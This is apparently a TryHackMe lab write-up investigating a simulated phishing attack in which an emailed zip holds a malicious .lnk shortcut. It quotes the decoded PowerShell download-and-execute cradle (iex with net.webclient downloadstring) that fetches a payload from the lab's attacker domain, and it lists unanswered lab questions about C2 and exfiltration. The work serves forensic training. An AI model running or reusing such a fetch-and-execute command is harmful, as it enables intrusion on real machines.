# Boogeyman 1 Room

<img src="images/boogeyman.png" width="40%" alt="logo">

This is a writeup for the Boogeyman 1 room which can be found on TryHackMe.

If you want to try this room for yourself here is the link: https://tryhackme.com/room/boogeyman1

This room is about analysing Tactics, Techniques, and Procedures executed by a threat group, starting from initial access to achieving their objectives.

The premise follows a person/group referred to as the **Boogeyman** and has sent a phishing email to Julianne containing a malicious document. She tried opening the document and her workstation has become compromised. So lets investigate!

## Email Analysis

Let's check out the email that caused the attack. For this I'll be using Thunderbird to view the email.

<img src="images/email.png" alt="email">

We can see the email is from **agriffin@bpakcaging.xyz** and sent to **julianne.westcott@hotmail.com**. We can also see that a file was attached named **Invoice.zip** which according to the email needs to be decrypted with the password **Invoice2023!**. This is most likely to obfuscate the real payload the attacker is sending so that it can bypass any security filters.

<img src="images/attachment.png" alt="file in email attachment">

If we delve deeper into the source contents of the email we can find more information on the sender.

<img src="images/DKIM-Signature.png" alt="DKIM signature">

I did a search for **DKIM**. Domain Keys Identified Mail Signing is used for proving an email is authorized by the domain owner, meaning its contents weren't altered during transit. In this case we can see that the signature for the unsubscribe button is from **elasticmail**.

Going back to the file that was sent, I decrypted it and was left with **Invoice_20230103.lnk**

<img src="images/file.png" alt="file">

**.lnk** files are commonly used to point to apps or files without having to duplicate files, it's essentially a shortcut tool. However, it can also be used for malicious means.

I used the **lnkparse** tool to find out more on what the file sent is trying to do.

<img src="images/lnk_command.png" alt="command for lnk">

Looking through the contents of the file I found this:

<img src="images/lnk_file.png" alt="lnk parse command">

We can see the file is using **powershell.exe** and is executing an encoded command. The command uses **-nop** which is short for **-NoProfile** which tells powershell to run the following command without loading other scripts to prevent conflict with other files. **-windowstyle hidden** is used to prevent a window openning up when the command runs. And then **-enc** is used to decode the following text. 

In legitimate use cases, encoding/decoding powershell commands is used to make scripts easier to write by preventing confusion with quotation marks or other special characters. In this case its being used to obfuscate the command so that it can pass through any **EDR**'s.

<img src="images/decoded_command.png" alt="decoded command">

After decoding in cyber chef we get:

>iex (new-object net.webclient).downloadstring('`http://files.bpakcaging.xyz/update`')

**iex** is shorthand for **Invoke-Expression** which is used for running code. We can also see in the command that its downloading contents from `http://files.bpakcaging.xyz/update`

## Endpoint Security

What are the domains used by the attacker for file hosting and C2? Provide the domains in alphabetical order. (e.g. a.domain.com,b.domain.com)

What is the name of the enumeration tool downloaded by the attacker?

What is the file accessed by the attacker using the downloaded sq3.exe binary? Provide the full file path with escaped backslashes.

What is the software that uses the file in Q3?

What is the name of the exfiltrated file?

What type of file uses the .kdbx file extension?

What is the encoding used during the exfiltration attempt of the sensitive file?

What is the tool used for exfiltration?

## Network Traffic Analysis

What software is used by the attacker to host its presumed file/payload server?

What HTTP method is used by the C2 for the output of the commands executed by the attacker?

What is the protocol used during the exfiltration activity?

What is the password of the exfiltrated file?

What is the credit card number stored inside the exfiltrated file?

